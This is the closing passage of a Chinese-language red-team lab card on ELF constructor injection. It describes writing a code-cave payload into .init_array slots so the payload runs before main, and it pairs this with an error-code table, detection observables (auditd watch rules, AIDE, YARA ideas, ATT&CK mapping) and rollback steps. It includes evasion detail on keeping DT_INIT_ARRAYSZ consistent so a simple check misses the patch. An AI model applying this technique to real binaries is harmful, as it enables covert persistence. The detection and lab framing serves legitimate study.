| `patch --mode append` | 载荷 VMA 写入 `.lab_initslots` 首槽；`DT_INIT_ARRAYSZ` 与 `.init_array` `sh_size` 各 +8、`.lab_initslots` 起点 +8 且大小 -8；`readelf -S -d` 数值一致；运行输出 prio=100、prio=200、载荷标记、`main` | 0 | `E_OK`（`elf.patched`/`readelf.verified`/`patched.exec.ok`） |
| `patch --pie` | 以 `-fPIE -pie` 重建 ET_DYN 基线；槽位仍写链接期 VMA（`cave_sh_addr + <ENTRY_OFFSET> + ctor_off`），loader 运行时叠加 `l_addr`；不写文件偏移 | 0 | `E_OK`（`variant_a.built`/`patched.exec.ok`） |
| 节区无空闲槽（`.lab_initslots` 缺失或 <8 字节） | `check_consistency(need_slots=True)` 在写盘前拒绝追加模式，原文件与备份不变 | 3 | `E_VERIFY`（`fatal`） |
| 代码洞剩余空间不足或 `<ENTRY_OFFSET>` 越界 | `find_cave` 校验 `entry_offset + len(payload.bin)` 不超过连续零区即拒绝；`<ENTRY_OFFSET>` 参数本身越出 `[0, 4096]` 归参数错误 | 3 或 1 | `E_VERIFY` / `E_ARG` |
| `DT_INIT_ARRAYSZ` 与实际不符或非 8 倍数 | `check_consistency` 与 `verify_with_readelf` 双重拦截；若手工改坏后强行运行，loader 按字节数遍历会忽略越界条目或越界取址导致无输出/SIGSEGV | 3 | `E_VERIFY`（`fatal`） |
| RELRO 使 `.init_array` 只读 | 全 RELRO 基线下磁盘修补可完成，但 `PT_GNU_RELRO` 覆盖 `.init_array` 时打 `WARN`；载荷或后续阶段若在运行期写 `.init_array` 会触发 SIGSEGV，需回退到 `-Wl,-z,norelro` 基线 | 0（告警）或运行崩溃 | `WARN branch.checked` / `E_INTERNAL` |
| 载荷重定位未处理（PIE 偏移） | `readelf -rW` 中 `.labpayload` 出现重定位即拒绝修补；槽位 VMA 不落在可执行 `PT_LOAD` 内同样拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 段不可执行 | `find_cave` 要求 `.text` 带 `SHF_EXECINSTR` 且所属 `PT_LOAD` 带 `PF_X`；否则拒绝修补；手工把载荷写入 RW 段则在运行时 SIGSEGV | 3（或运行崩溃 2） | `E_VERIFY` / `E_INTERNAL` |
| `<ELF_BACKUP>` 已存在 | 拒绝覆盖备份，提示先 `restore` 或另选路径，防止丢失原始基线 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config` 不存在或不可读 | 不进入合并流程；权限拒绝按权限错误退出 | 1 或 4 | `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、顶层非对象、超 1 MiB | 文件层拒绝，不读取环境变量层 | 3 | `E_JSON` |
| `<LOG_LEVEL>` 非枚举、`<ENTRY_OFFSET>` 非整数或越界、`--mode` 非法 | 参数校验失败，不写文件 | 1 | `E_ARG` |
| `pyelftools`/gcc/binutils 缺失或版本不满足 | `require_deps` 在写盘前拒绝；`--help` 仍可显示用法 | 3 | `E_VERIFY` |

## 对应检测观测

以下观测点按库内 [Linux 持久化全景检测映射](../../../检测响应/持久化与启动链/Linux持久化全景/检测映射.md) 第 1–3 节、[Linux 进程注入与内存执行检测映射](../../../Linux/Linux与内核攻防/Linux进程注入与内存执行/检测映射.md) 第 2–4 节与 [ELF 代码节](../../../二进制/可执行文件/CTF-Wiki/ELF/结构/代码节.md) 整理；本卡只做文档核对，**未编译、未运行、未采集 auditd/AIDE 事件**，字段与规则阈值需在目标发行版上取基线。

- **ELF 哈希与节区差异**：修补前后 `<VICTIM_ELF>` 的 SHA-256 必然变化；`diff_observables` 统计变更字节数（变体 B `replace` 约为载荷字节数加 8 字节槽位，`append` 另加节头与 `.dynamic` 字段改动，具体随编译器布局变化）。`readelf -S -d` 可比对 `.init_array` 的 `Addr`/`Off`/`Size`、`.lab_initslots` 的大小与起点、`DT_INIT_ARRAY` 与 `DT_INIT_ARRAYSZ`；`append` 模式下 `.init_array` `sh_size` 与 `DT_INIT_ARRAYSZ` 同步 +8，`.lab_initslots` 同步收缩 8 字节，节区与动态标签仍一致，因此**只看 `DT_INIT_ARRAYSZ == .init_array sh_size` 不能排除修补**，需与基线哈希、`.text` 代码洞内容与节头内容联合比对。AIDE、osquery `file_events` 或自建哈希基线对可执行文件的定期比对可直接命中，误报来自正常升级、重装与包管理器写入；需把 `dpkg`/`rpm`/`dnf` 与构建工具列入基线白名单。对应规则名与阈值**写卡时回填**。
- **构造器在 `main` 前产生的进程/文件/网络行为**：`ld.so` 在 `DT_INIT_ARRAY` 回调时尚未进入 `main`，但 `execve` 已完成，因此 `auditd -a always,exit -F arch=b64 -S execve` / `sched_process_exec` 只记录该二进制本身，不记录「构造器」这一独立事件；要区分构造器行为与 `main` 行为，需结合 `eBPF` 在 `_dl_init` 或 `__libc_start_main` 附近的栈/时间点采集（如 uprobe/kprobe 或 `execve` 后的首个 `openat`/`connect`/`write` 时间戳），再与二进制的 `.init_array` 静态解析结果关联。本卡默认载荷只写 stdout 标记，故除进程创建与终端输出外无额外文件/网络行为；若读者替换 `<PAYLOAD_SOURCE>` 为访问文件、本地回环服务或派生子进程的测试载荷，会同步出现 `openat`/`write`/`connect`（回环地址 `127.0.0.1`）、`fork`/`execve` 等审计记录。构造器先于 `main` 还包括依赖库的 `.init_array`，不能把任意早期行为都归因为被修补二进制。对应规则名与阈值**写卡时回填**。
- **auditd 对二进制写入的审计**：修补以临时文件加 `os.replace`（底层 `rename`/`renameat2`）方式原地替换 `<VICTIM_ELF>`，并伴随 `chmod +x`（`fchmodat`/`chmod`）。可在隔离靶场对自备目录加路径规则例如 `-w <LAB_BIN_DIR> -p wa -k elf_ctor_patch`（实际路径按靶场替换），记录 `SYSCALL`/`PATH`/`CWD`/`PROCTITLE` 中的 `comm`、`exe`、`auid`、`uid`；`execve` 规则可记录随后对新哈希二进制的执行。目录 watch 不保证递归覆盖子目录，审计事件也不说明写入的字节语义；若打包/构建流程频繁写同一目录，误报高，需按 `exe` 与紧随其后的 `execve` 关联。规则写法参考 [Linux 审计日志](../../../Linux/审计日志/README.md) 与 [Linux 持久化全景检测映射](../../../检测响应/持久化与启动链/Linux持久化全景/检测映射.md) 第 3 节。对应规则名与阈值**写卡时回填**。
- **AIDE 与文件完整性告警**：AIDE 数据库保存文件大小、mtime、ctime、inode、权限与 SHA-256/SHA-512 哈希；对 `<VICTIM_ELF>` 的修补会同时改变大小（追加模式 +8 字节）与哈希，`chmod +x` 可能改变 ctime/权限。AIDE 只在 `aide --check` 采样时刻发现差异，无法指出写入进程，也不覆盖 `/tmp`、`/dev/shm` 等通常排除目录；与 auditd 的写入事件按时间对齐可补齐归因。规则名与告警分级**写卡时回填**；YARA 侧可针对 `.init_array` 条目指向 `.text` 代码洞而非常规构造器范围、以及 `.text` 中出现的 `syscall` 字节模式做静态筛查，误报来自手工汇编、JIT 与加壳程序，见 [YARA 文件规则 README](../../../检测响应/YARA文件规则/README.md) 与 [Sigma 规则 README](../../../检测响应/Sigma规则/README.md)。
- **ATT&CK 回填**：按机制推导主映射 **`T1547`**（Boot or Logon Autostart Execution：构造器在程序启动、进入 `main` 前自动执行，对应库内 [Linux 持久化全景检测映射](../../../检测响应/持久化与启动链/Linux持久化全景/检测映射.md) 的启动链观测面），关联 **`T1574.006`**（Dynamic Linker Hijacking：同属 `ld.so` 初始化阶段的用户态劫持面，对照相邻卡 R-C2X-263 的 `LD_PRELOAD`/`ld.so.preload`）、**`T1027`**（Obfuscated Files or Information：载荷以普通字节藏于自备 ELF 的 `.text` 代码洞）与 **`T1565.001`**（Data Manipulation: Stored Data Manipulation：对磁盘 ELF 节头、`.dynamic` 与槽位的静态改写）。MITRE ATT&CK 页面见 <https://attack.mitre.org/techniques/T1547/>、<https://attack.mitre.org/techniques/T1574/006/>、<https://attack.mitre.org/techniques/T1027/>、<https://attack.mitre.org/techniques/T1565/001/>（编号与名称仅作出处标注）。本卡专属检测规则映射条目、规则名与阈值**写卡时回填**，不编造未入库规则。

## 清理与回滚

- **主回滚（备份还原）**：在隔离靶场执行 `python3 elf_ctor_lab.py restore`，脚本用 `shutil.copy2` 把 `<ELF_BACKUP>` 复制回 `<VICTIM_ELF>`、`chmod 755` 并核对 SHA-256；复验 `python3 elf_ctor_lab.py selftest` 退出 0、`readelf -S -d <VICTIM_ELF>` 中 `.init_array` `sh_size` 与 `DT_INIT_ARRAYSZ` 回到基线值、`sha256sum <VICTIM_ELF> <ELF_BACKUP>` 两行哈希一致。
- **手工等价命令**：`cp <ELF_BACKUP> <VICTIM_ELF> && chmod +x <VICTIM_ELF> && cmp -s <ELF_BACKUP> <VICTIM_ELF>`；如补丁中途失败且备份尚未建立，直接删除自备 `<VICTIM_ELF>` 并用 `python3 elf_ctor_lab.py build-a` 重建，不恢复或覆盖任何系统文件。
- **临时产物**：脚本在 `finally` 中删除临时目录内的 `ctor.c`、`lab_layout.ld`、`payload.c`、`payload.o`、`payload.bin`、`payload_check.so`；另删除 `python3 -m py_compile` 产生的 `__pycache__`、重定向的 `stderr` JSONL 日志与临时 `cskf.json`；核对仓库与靶场只留本卡 Markdown（以及靶场内的自备二进制与备份，按需一并删除）。
- **环境变量与审计配置**：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_VICTIM_ELF`、`CSKF_PAYLOAD_SOURCE`、`CSKF_ELF_BACKUP`、`CSKF_ENTRY_OFFSET`（Bash `unset ...`）；若为采集临时添加 auditd 路径 watch 或 AIDE 基线，先 `auditctl -D`/`augenrules --load` 恢复原规则并复验 `auditctl -l`，恢复 AIDE 数据库与配置后重新初始化基线；不要删除非本实验创建的规则或数据库。
- **确认边界**：复验 `readelf -d <VICTIM_ELF>` 无新增 `DT_NEEDED`、系统目录未被写入、`cmp` 结果与备份一致；如使用一次性隔离虚拟机，可直接回滚快照并核对无残留进程与监听端口。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4、依赖基线与第 7 节分段注释规则）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-264 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)（目录用途；本次按限制只写目标卡，未改 README 与交接表）。
- [ELF 代码节](../../../二进制/可执行文件/CTF-Wiki/ELF/结构/代码节.md)（`.init`/`.init_array` 在 `main` 前执行与依赖初始化顺序）、[ELF 动态链接相关节](../../../二进制/可执行文件/CTF-Wiki/ELF/结构/动态链接相关节.md)（`DT_INIT`、`DT_INIT_ARRAY`、`DT_INIT_ARRAYSZ` 标签语义）、[程序加载](../../../二进制/可执行文件/CTF-Wiki/ELF/程序加载.md)（`PT_LOAD` 与段映射基础）。CTF Wiki 上游许可见该目录 README，本卡仅引用机制事实与相对链接，未复制其正文。
- [Linux 持久化全景检测映射](../../../检测响应/持久化与启动链/Linux持久化全景/检测映射.md)、[Linux 进程注入与内存执行检测映射](../../../Linux/Linux与内核攻防/Linux进程注入与内存执行/检测映射.md)、[Linux 审计日志](../../../Linux/审计日志/README.md)、[Sigma 规则 README](../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../检测响应/YARA文件规则/README.md)、[C2 流量与协议特征检测映射](../C2流量与协议特征/检测映射.md)：观测面、规则方向与 ATT&CK 编号对照。

### 官方文档与外部核对

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| System V ABI / ELF 规范（动态节与初始化数组） | <https://refspecs.linuxfoundation.org/elf/gabi4+/ch5.dynamic.html> ；<https://refspecs.linuxfoundation.org/elf/gabi4+/ch4.sect.html> | `DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ` 的指针数组与字节大小语义、`.init_array` 节类型（尚未在靶场逐项实测） |
| GNU ld 手册（INSERT、init_array 排序） | <https://sourceware.org/binutils/docs/ld/INSERT.html> ；<https://sourceware.org/binutils/docs/ld/Orphan-Sections.html> | `INSERT AFTER` 将自定义节插入默认链接脚本布局（基线布局设计依据） |
| GNU objcopy / readelf 手册 | <https://sourceware.org/binutils/docs/binutils/objcopy.html> ；<https://sourceware.org/binutils/docs/binutils/readelf.html> | `-O binary -j` 抽取节字节、`-S`/`-d`/`-l`/`-r` 校验节区、动态标签、程序头与重定位 |
| GCC 函数属性 | <https://gcc.gnu.org/onlinedocs/gcc/Function-Attributes.html> | `__attribute__((constructor(priority)))` 与小优先级先执行的语义 |
| pyelftools 官方文档（elftools） | <https://github.com/eliben/pyelftools> | `ELFFile.iter_sections()`/`iter_segments()`/`.dynamic` 解析接口，版本基线 0.29+ |
| MITRE ATT&CK：T1547、T1574.006、T1027、T1565.001 | <https://attack.mitre.org/techniques/T1547/> ；<https://attack.mitre.org/techniques/T1574/006/> ；<https://attack.mitre.org/techniques/T1027/> ；<https://attack.mitre.org/techniques/T1565/001/> | 启动自动执行、动态链接器劫持、信息混淆与存储数据篡改编号（按机制推导的映射，待维护者复核） |

### 许可

本卡文字与所附 Python/C/链接脚本源码为项目原创内容，采用 MIT 许可（项目补写），编写日期 2026-12-23。文中引用的 GNU 工具、gcc、Python、pyelftools、CTF Wiki、MITRE ATT&CK 名称、编号与 URL 归各自发布方所有，仅作出处标注与事实核对；内嵌 `ctor.c`/`payload.c`/`lab_layout.ld` 均为自写教学模板，未复制上游攻击代码。示例中的 `./lab/victim`、`[LAB]` 标记、示例时间戳与 SHA-256 前 8 位均为隔离靶场占位或虚构值，不含真实 C2 地址、令牌、凭据、密钥、外部服务地址与真实恶意代码。

取得日期：2026-12-23。
